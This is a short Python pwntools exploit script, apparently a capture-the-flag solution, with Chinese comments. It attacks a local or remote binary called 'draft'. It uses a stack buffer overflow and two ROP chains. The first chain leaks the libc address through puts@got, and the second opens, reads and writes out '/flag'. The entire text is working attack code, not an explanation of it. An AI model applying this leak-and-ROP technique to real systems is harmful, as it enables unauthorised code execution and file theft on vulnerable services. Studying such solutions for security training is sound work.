#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
elf = ELF('./draft', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./draft')

POP_RDI, POP_RSI, POP_RDX = 0x401176, 0x40117b, 0x401180
OFFSET = 0x50 + 8
SCRATCH = 0x404800
DIAG = "[诊断] 超出缓冲区，校验失败，转储现场：".encode()


def dump():
    p.recvn(0x40)
    p.recvline()


# 第一轮：write(1, puts@got, 8) 泄 libc，然后回 main
p.recvuntil(b'note> ')
p.sendline(
    b'A' * OFFSET
    + p64(POP_RDI) + p64(1)
    + p64(POP_RSI) + p64(elf.got['puts'])
    + p64(POP_RDX) + p64(8)
    + p64(elf.plt['write'])
    + p64(0x401371)
)
p.recvuntil(DIAG)
dump()
libc.address = u64(p.recvn(8)) - libc.sym['puts']

# 第二轮：open("/flag") -> read -> write
p.recvuntil(b'note> ')
rop = b'A' * OFFSET
rop += p64(POP_RDI) + p64(0) + p64(POP_RSI) + p64(SCRATCH) + p64(POP_RDX) + p64(6) + p64(libc.sym['read'])
rop += p64(POP_RDI) + p64(SCRATCH) + p64(POP_RSI) + p64(0) + p64(POP_RDX) + p64(0) + p64(libc.sym['open'])
rop += p64(POP_RDI) + p64(3) + p64(POP_RSI) + p64(SCRATCH) + p64(POP_RDX) + p64(0x100) + p64(libc.sym['read'])
rop += p64(POP_RDI) + p64(1) + p64(POP_RSI) + p64(SCRATCH) + p64(POP_RDX) + p64(0x100) + p64(libc.sym['write'])

p.sendline(rop)
p.recvuntil(DIAG)
dump()
p.send(b'/flag\x00')          # 不能 sendline，带换行 open 会失败

out = p.recvall(timeout=3)
print(out.split(b'\x00')[0].decode(errors='replace'), end='')
